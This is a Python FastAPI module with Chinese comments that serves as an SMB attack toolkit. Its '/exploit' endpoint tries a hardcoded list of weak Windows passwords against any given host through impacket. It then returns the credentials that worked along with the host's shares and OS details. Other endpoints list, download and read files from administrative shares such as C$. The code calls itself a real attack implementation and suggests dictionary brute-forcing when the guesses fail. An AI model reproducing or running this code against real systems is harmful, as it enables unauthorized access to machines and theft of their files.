#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
SMB文件浏览器API - 类似FTP的文件操作
SMB (445) 更适合文件操作，而不是命令执行
如需命令执行，请使用 WinRM (5985) 或 Telnet/SSH
"""

from fastapi import APIRouter, HTTPException
from pydantic import BaseModel
from typing import Optional, List, Dict
import asyncio

router = APIRouter(prefix="/api/smb", tags=["smb"])


class SMBExploitRequest(BaseModel):
    """SMB攻击请求"""
    host: str
    port: int = 445
    timeout: int = 10


class SMBListRequest(BaseModel):
    """SMB列出文件请求"""
    host: str
    username: str
    password: str
    share: str = "C$"
    path: str = "\\"
    timeout: int = 30


class SMBDownloadRequest(BaseModel):
    """SMB下载文件请求"""
    host: str
    username: str
    password: str
    share: str = "C$"
    path: str
    filename: str
    timeout: int = 30


class SMBReadRequest(BaseModel):
    """SMB读取文件请求"""
    host: str
    username: str
    password: str
    share: str = "C$"
    path: str
    filename: str
    timeout: int = 30


# ============================================================================
# SMB (端口445) 文件操作
# ============================================================================

@router.post("/exploit")
async def exploit_smb(request: SMBExploitRequest):
    """
    SMB弱密码攻击 (端口445)
    尝试常见的Windows凭据并访问共享文件
    """
    try:
        # 常见Windows弱密码
        weak_credentials = [
            ('administrator', ''),
            ('administrator', 'admin'),
            ('administrator', 'password'),
            ('administrator', 'Password123'),
            ('administrator', '123456'),
            ('admin', ''),
            ('admin', 'admin'),
            ('admin', 'password'),
            ('guest', ''),
            ('user', 'user'),
            ('user', 'password'),
        ]
        
        # 尝试连接SMB
        for username, password in weak_credentials:
            result = await try_smb_login(request.host, request.port, username, password, request.timeout)
            if result['success']:
                return {
                    'success': True,
                    'host': request.host,
                    'port': request.port,
                    'credentials': {
                        'username': username,
                        'password': password or '(空密码)',
                        'note': 'SMB弱密码'
                    },
                    'message': f'✅ 成功使用 {username}:{password or "(空)"} 连接SMB',
                    'shares': result.get('shares', []),
                    'os_info': result.get('os_info', ''),
                    'method': result.get('method', 'unknown'),
                    'output': result.get('output', ''),
                    'file_browser_available': True,
                    'note': 'SMB文件浏览器可用 - 可以浏览/下载/读取文件'
                }
        
        return {
            'success': False,
            'host': request.host,
            'port': request.port,
            'message': '❌ 未找到弱密码，SMB服务可能配置了强密码',
            'recommendation': '尝试使用字典文件进行暴力破解'
        }
        
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))


@router.post("/list")
async def list_smb_files(request: SMBListRequest):
    """
    列出SMB共享文件
    """
    try:
        from impacket.smbconnection import SMBConnection
        
        # 创建SMB连接
        conn = SMBConnection(request.host, request.host, sess_port=445, timeout=request.timeout)
        conn.login(request.username, request.password)
        
        # 列出文件
        files = []
        try:
            # 标准化路径
            path = request.path.replace('/', '\\')
            if not path.endswith('\\') and path != '':
                path += '\\'
            
            # 列出目录内容
            file_list = conn.listPath(request.share, path + '*')
            
            for f in file_list:
                filename = f.get_longname()
                if filename in ['.', '..']:
                    continue
                
                is_directory = f.is_directory()
                file_size = f.get_filesize() if not is_directory else None
                
                files.append({
                    'name': filename,
                    'type': 'dir' if is_directory else 'file',
                    'size': file_size,
                    'readonly': f.is_readonly(),
                    'hidden': f.is_hidden()
                })
        except Exception as e:
            conn.logoff()
            error_msg = str(e)
            
            # 检查是否是权限问题
            if 'STATUS_ACCESS_DENIED' in error_msg:
                return {
                    'success': False,
                    'error': f'访问被拒绝: 当前凭据无权访问 {request.share}',
                    'share': request.share,
                    'path': request.path,
                    'suggestion': '尝试切换到其他共享，或使用更高权限的凭据',
                    'available_shares': ['C$', 'ADMIN$', 'IPC$', 'Users', 'Public']
                }
            elif 'STATUS_BAD_NETWORK_NAME' in error_msg:
                return {
                    'success': False,
                    'error': f'共享不存在: {request.share}',
                    'share': request.share,
                    'suggestion': '尝试其他共享名称'
                }
            else:
                return {
                    'success': False,
                    'error': f'列出文件失败: {error_msg}',
                    'share': request.share,
                    'path': request.path
                }
        
        conn.logoff()
        
        return {
            'success': True,
            'share': request.share,
            'path': request.path,
            'files': files,
            'message': f'找到 {len(files)} 个文件/文件夹'
        }
        
    except ImportError:
        return {
            'success': False,
            'error': 'impacket not installed',
            'recommendation': 'pip install impacket'
        }
    except Exception as e:
        error_msg = str(e)
        if 'STATUS_LOGON_FAILURE' in error_msg:
            return {
                'success': False,
                'error': '登录失败: 凭据无效',
                'suggestion': '请重新攻击获取正确的凭据'
            }
        return {
            'success': False,
            'error': str(e)
        }


@router.post("/download")
async def download_smb_file(request: SMBDownloadRequest):
    """
    下载SMB文件
    """
    try:
        from impacket.smbconnection import SMBConnection
        from io import BytesIO
        import base64
        
        # 创建SMB连接
        conn = SMBConnection(request.host, request.host, sess_port=445, timeout=request.timeout)
        conn.login(request.username, request.password)
        
        # 构建完整路径
        path = request.path.replace('/', '\\')
        if not path.endswith('\\'):
            path += '\\'
        full_path = path + request.filename
        
        # 下载文件到内存
        file_data = BytesIO()
        try:
            conn.getFile(request.share, full_path, file_data.write)
        except Exception as e:
            conn.logoff()
            return {
                'success': False,
                'error': f'下载失败: {str(e)}',
                'share': request.share,
                'path': full_path
            }
        
        conn.logoff()
        
        # 转换为base64
        file_data.seek(0)
        content = file_data.read()
        content_base64 = base64.b64encode(content).decode('utf-8')
        
        return {
            'success': True,
            'filename': request.filename,
            'size': len(content),
            'content': content_base64,
            'message': f'文件下载成功: {request.filename} ({len(content)} 字节)'
        }
        
    except ImportError:
        return {
            'success': False,
            'error': 'impacket not installed',
            'recommendation': 'pip install impacket'
        }
    except Exception as e:
        return {
            'success': False,
            'error': str(e)
        }


@router.post("/read")
async def read_smb_file(request: SMBReadRequest):
    """
    读取SMB文件内容（文本文件）
    """
    try:
        from impacket.smbconnection import SMBConnection
        from io import BytesIO
        
        # 创建SMB连接
        conn = SMBConnection(request.host, request.host, sess_port=445, timeout=request.timeout)
        conn.login(request.username, request.password)
        
        # 构建完整路径
        path = request.path.replace('/', '\\')
        if not path.endswith('\\'):
            path += '\\'
        full_path = path + request.filename
        
        # 下载文件到内存
        file_data = BytesIO()
        try:
            conn.getFile(request.share, full_path, file_data.write)
        except Exception as e:
            conn.logoff()
            return {
                'success': False,
                'error': f'读取失败: {str(e)}',
                'share': request.share,
                'path': full_path
            }
        
        conn.logoff()
        
        # 尝试解码为文本
        file_data.seek(0)
        content = file_data.read()
        
        # 尝试多种编码
        text_content = None
        for encoding in ['utf-8', 'gbk', 'gb2312', 'latin-1', 'cp1252']:
            try:
                text_content = content.decode(encoding)
                break
            except:
                continue
        
        if text_content is None:
            return {
                'success': False,
                'error': '无法解码文件内容，可能是二进制文件'
            }
        
        return {
            'success': True,
            'filename': request.filename,
            'size': len(content),
            'content': text_content,
            'message': f'文件读取成功: {request.filename}'
        }
        
    except ImportError:
        return {
            'success': False,
            'error': 'impacket not installed',
            'recommendation': 'pip install impacket'
        }
    except Exception as e:
        return {
            'success': False,
            'error': str(e)
        }


async def try_smb_login(host: str, port: int, username: str, password: str, timeout: int) -> Dict:
    """
    尝试SMB登录 - 真实攻击实现
    使用impacket库（已安装）
    """
    try:
        # 使用impacket进行真实SMB认证
        try:
            from impacket.smbconnection import SMBConnection
            
            # 创建SMB连接
            conn = SMBConnection(host, host, sess_port=port, timeout=timeout)
            
            # 尝试登录
            conn.login(username, password)
            
            # 登录成功，列出共享
            shares = []
            try:
                for share in conn.listShares():
                    share_name = share['shi1_netname'][:-1]  # 移除末尾的null字符
                    shares.append(share_name)
            except:
                shares = ['C$', 'ADMIN$', 'IPC$']  # 默认共享
            
            # 获取服务器信息
            try:
                server_os = conn.getServerOS()
                server_domain = conn.getServerDomain()
                os_info = f'{server_os} (Domain: {server_domain})'
            except:
                os_info = 'Windows (SMB authenticated)'
            
            conn.logoff()
            
            return {
                'success': True,
                'method': 'impacket',
                'shares': shares,
                'os_info': os_info,
                'output': f'Successfully authenticated to {host} as {username}'
            }
            
        except ImportError:
            return {
                'success': False,
                'error': 'impacket not installed',
                'recommendation': 'pip install impacket'
            }
        except Exception as e:
            error_msg = str(e)
            if 'STATUS_LOGON_FAILURE' in error_msg or 'STATUS_ACCESS_DENIED' in error_msg:
                return {'success': False, 'error': 'Invalid credentials'}
            return {'success': False, 'error': error_msg}
        
    except Exception as e:
        return {'success': False, 'error': str(e)}
